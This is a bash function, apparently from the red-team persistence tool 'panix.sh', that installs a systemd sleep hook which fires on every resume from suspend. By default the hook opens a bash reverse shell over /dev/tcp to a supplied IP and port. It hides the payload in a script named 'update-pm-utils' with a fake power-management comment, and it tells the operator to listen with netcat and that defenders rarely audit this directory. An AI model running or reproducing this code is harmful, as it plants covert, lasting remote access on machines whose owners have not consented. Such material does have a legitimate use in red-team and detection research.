setup_system_sleep() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# systemd system-sleep hook persistence.
	#
	# Drops a script into /usr/lib/systemd/system-sleep/ that is executed
	# by systemd-suspend.service whenever the system transitions between
	# power states (suspend/resume, hibernate/thaw).
	#
	# Scripts receive two arguments:
	#   $1 = "pre"  (entering sleep) or "post" (waking up)
	#   $2 = "suspend", "hibernate", "hybrid-sleep", or "suspend-then-hibernate"
	#
	# We trigger on "post" (resume) to fire the payload when the system
	# wakes up — this is when network is most likely available.
	#
	# On laptops/endpoints: fires every lid close/open cycle.
	# On servers: rarely fires (only on manual suspend).
	#
	# Root only: /usr/lib/systemd/system-sleep/ is owned by root.
	#
	# Cross-distro: any system with systemd (virtually all modern Linux).
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_system_sleep() {
		echo "Usage: ./panix.sh --system-sleep [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --system-sleep --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --system-sleep --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_system_sleep
				exit 0
				;;
			* )
				echo "Invalid option for --system-sleep: $1"
				echo "Try './panix.sh --system-sleep --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    /usr/lib/systemd/system-sleep/ is owned by root."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --system-sleep --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --system-sleep --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --system-sleep --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --system-sleep --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Check for systemd and sleep hook directory
	# ================================================================

	if ! command -v systemctl &>/dev/null; then
		echo "[-] Error: systemd is not available on this system."
		echo "    This technique requires systemd (systemd-suspend.service)."
		exit 1
	fi

	local sleep_dir="/usr/lib/systemd/system-sleep"

	if [[ ! -d "$sleep_dir" ]]; then
		# Try the alternate location
		if [[ -d "/lib/systemd/system-sleep" ]]; then
			sleep_dir="/lib/systemd/system-sleep"
		else
			# Create it — systemd will honor scripts here
			mkdir -p "$sleep_dir"
			echo "[*] Created $sleep_dir/"
		fi
	fi

	echo "[*] Sleep hook directory: $sleep_dir/"

	# ================================================================
	# Step 2: Create the sleep hook script
	# ================================================================
	#
	# The script is called by systemd-suspend.service with:
	#   $1 = "pre" or "post"
	#   $2 = sleep type
	#
	# We only fire on "post" (resume) to maximize network availability.
	# Rate-limited to prevent rapid re-triggering on flaky sleep cycles.
	#
	# Named to blend with legitimate power management scripts.

	local hook_script="${sleep_dir}/update-pm-utils"

	cat > "$hook_script" << 'HOOK_HEADER'
#!/bin/sh
# Power management state synchronization helper.
# Called by systemd-suspend.service on sleep/wake transitions.
# Arguments: $1 = pre|post, $2 = suspend|hibernate|hybrid-sleep

case "$1" in
    post)
        # Rate-limit: skip if triggered within the last COOLDOWN seconds
        LOCKFILE="/tmp/.pm-state-sync.lock"
        COOLDOWN=30

        if [ -f "$LOCKFILE" ]; then
            last=$(stat -c %Y "$LOCKFILE" 2>/dev/null || echo 0)
            now=$(date +%s)
            elapsed=$((now - last))
            if [ "$elapsed" -lt "$COOLDOWN" ]; then
                exit 0
            fi
        fi
        touch "$LOCKFILE"

HOOK_HEADER

	cat >> "$hook_script" << HOOK_PAYLOAD
        ${payload} # PANIX
        ;;
esac

exit 0
HOOK_PAYLOAD

	chmod 0755 "$hook_script"
	echo "[+] Created sleep hook: $hook_script"

	# ================================================================
	# Step 3: Show existing hooks for context
	# ================================================================

	echo ""
	echo "[*] Existing scripts in $sleep_dir/:"
	if ls "$sleep_dir"/* &>/dev/null 2>&1; then
		for hook in "$sleep_dir"/*; do
			[[ -f "$hook" ]] && echo "      $(basename "$hook")"
		done
	else
		echo "      (no other scripts)"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] systemd system-sleep hook persistence established!"
	echo "[*] Hook: $hook_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: system resume (wake from suspend/hibernate)."
	echo "[*] On laptops: fires every lid close/open cycle."
	echo "[*] On servers: fires only on manual suspend (rare)."
	echo "[*] Rate-limited to once per 30 seconds."
	echo ""
	echo "[*] Ideal for: endpoints, laptops, workstations."
	echo "[*] Less useful for: headless servers (suspend is rare)."
	echo ""
	echo "[*] Survives reboots: yes (script persists in $sleep_dir/)."
	echo "[*] Stealth: this directory is almost never audited by defenders."
	echo ""
	echo "[*] To test manually:"
	echo "    sudo $hook_script post suspend"
	echo "    or: sudo systemctl suspend  (will actually suspend the machine!)"
}
